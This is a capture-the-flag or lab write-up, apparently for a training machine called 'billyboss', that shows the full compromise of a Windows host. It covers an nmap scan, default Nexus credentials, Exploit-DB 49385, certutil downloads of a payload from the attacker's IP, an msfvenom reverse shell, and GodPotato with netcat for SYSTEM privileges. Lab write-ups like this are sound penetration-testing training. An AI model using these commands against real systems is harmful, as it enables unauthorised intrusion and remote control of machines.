## Initial Foothold

Port scan `192.168.111.61`
```
PORT      STATE SERVICE          VERSION
21/tcp    open  ftp              Microsoft ftpd
| ftp-syst: 
|_  SYST: Windows_NT
80/tcp    open  http             Microsoft IIS httpd 10.0
| http-methods: 
|_  Supported Methods: GET HEAD
|_http-favicon: Unknown favicon MD5: 8D9ADDAFA993A4318E476ED8EB0C8061
|_http-title: BaGet
|_http-server-header: Microsoft-IIS/10.0
|_http-cors: HEAD GET POST PUT DELETE TRACE OPTIONS CONNECT PATCH
135/tcp   open  msrpc?
139/tcp   open  netbios-ssn?
445/tcp   open  microsoft-ds?
8081/tcp  open  blackice-icecap?
| fingerprint-strings: 
|   GetRequest: 
|     HTTP/1.1 200 OK
|     Date: Sun, 13 Dec 2026 15:27:33 GMT
|     Server: Nexus/3.21.0-05 (OSS)
|     X-Content-Type-Options: nosniff
|     X-Frame-Options: DENY
|     X-XSS-Protection: 1; mode=block
|     Content-Type: text/html
|     Last-Modified: Sun, 13 Dec 2026 15:27:34 GMT
|     Pragma: no-cache
|     Cache-Control: no-cache, no-store, max-age=0, must-revalidate, post-check=0, pre-check=0
|     Expires: 0
|     Content-Length: 10196
|     <!DOCTYPE html>
|     <html lang="en">
|     <head>
|     <title>Nexus Repository Manager</title>
|     <meta http-equiv="Content-Type" content="text/html; charset=utf-8"/>
|     <meta name="description" content="Nexus Repository Manager"/>
|     <meta http-equiv="X-UA-Compatible" content="IE=edge"/>
|     <!--[if lt IE 9]>
|     <script>(new Image).src="http://192.168.111.61:8081/static/rapture/resources/favicon.ico?_v=3.21.0-05&_e=OSS"</script>
|     <![endif]-->
|_    <link rel="icon" type="image/png" href="http://192.168.111.61:8081/static
49664/tcp open  unknown
49665/tcp open  unknown
49666/tcp open  unknown
49667/tcp open  unknown
49668/tcp open  unknown
49669/tcp open  unknown

```
Ports
- 21 (ftp) - failed anonymous login
- 135, 445 (smb) - failed smb login. enum4linux failed
- 80 (web) - baget website.
- 8081 (web) - Sonatype Sonatype Nexus Repository Manager OSS 3.21.0-05. Found an exploit on exploitdb that could potentially work. https://www.exploit-db.com/exploits/49385

This exploit requires an authenticated login and `admin:password` is not the right creds. We found some creds under seclists. 
```
──(kali㉿kali)-[~/offsec/billyboss]
└─$ cd /usr/share/seclists/Passwords
┌──(kali㉿kali)-[/usr/share/seclists/Passwords]
└─$ grep -r 'Sonatype Nexus'
Default-Credentials/default-passwords.csv:Sonatype Nexus Repository Manager,admin,admin123,https://help.sonatype.com/repomanager2/maven-and-other-build-tools/sbt
Default-Credentials/default-passwords.csv:Sonatype Nexus Repository Manager,nexus,nexus,
```

We can login with `nexus:nexus`. Now that we got the creds, we can edit the exploit python script with the below info.
```
URL='http://192.168.111.61:8081'
CMD='certutil -urlcache -f http://192.168.45.161/payload.exe payload.exe'
USERNAME='nexus'
PASSWORD='nexus'
```

Cook up an msfvenom reverse exe shell.
```
┌──(kali㉿kali)-[~/offsec/billyboss]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.161 LPORT=8081 -f exe -o payload.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: payload.exe

┌──(kali㉿kali)-[~/offsec/billyboss]
└─$ python -m http.server 80                                                                       
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
192.168.111.61 - - [13/Dec/2026 11:39:14] "GET /payload.exe HTTP/1.1" 200 -
192.168.111.61 - - [13/Dec/2026 11:39:14] "GET /payload.exe HTTP/1.1" 200 -

┌──(kali㉿kali)-[~/offsec/billyboss]
└─$ python3 49385.py
Logging in
Logged in successfully
Command executed
```

We successfully uploaded the reverse shell exe. Now we just have to execute it. Change the python script to below, changing the CMD field. Call the python script again and obtained a reverse shell at port 8081.
```
URL='http://192.168.111.61:8081'
CMD='payload.exe'
USERNAME='nexus'
PASSWORD='nexus'

┌──(kali㉿kali)-[~/offsec/billyboss]
└─$ python3 49385.py
Logging in
Logged in successfully
Command executed
```
## Privesc

```
C:\Users\nathan\Nexus\nexus-3.21.0-05>whoami /all
whoami /all

USER INFORMATION
----------------

User Name        SID                                           
================ ==============================================
billyboss\nathan S-1-5-21-2389609380-2620298947-1153829925-1001


GROUP INFORMATION
-----------------

Group Name                           Type             SID          Attributes                                        
==================================== ================ ============ ==================================================
Everyone                             Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                        Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\SERVICE                 Well-known group S-1-5-6      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                        Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users     Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization       Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account           Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
LOCAL                                Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication     Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level Label            S-1-16-12288                                                   


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeShutdownPrivilege           Shut down the system                      Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeUndockPrivilege             Remove computer from docking station      Disabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
SeTimeZonePrivilege           Change the time zone                      Disabled


C:\Users\nathan\Nexus\nexus-3.21.0-05>
```

SeImpersonatePrivilege means GodPotato4.

```
certutil -urlcache -f http://192.168.45.161/GodPotato-NET4.exe Godpotato.exe
certutil -urlcache -f http://192.168.45.161/nc.exe nc.exe

Godpotato.exe -cmd "cmd /c C:\Users\nathan\Desktop\nc.exe 192.168.45.161 445 -e cmd.exe"
```

Caught reverse shell with nt authority but its buggy lol (not showing nt authority).
```
C:\Windows\system32>whoami
whoami


```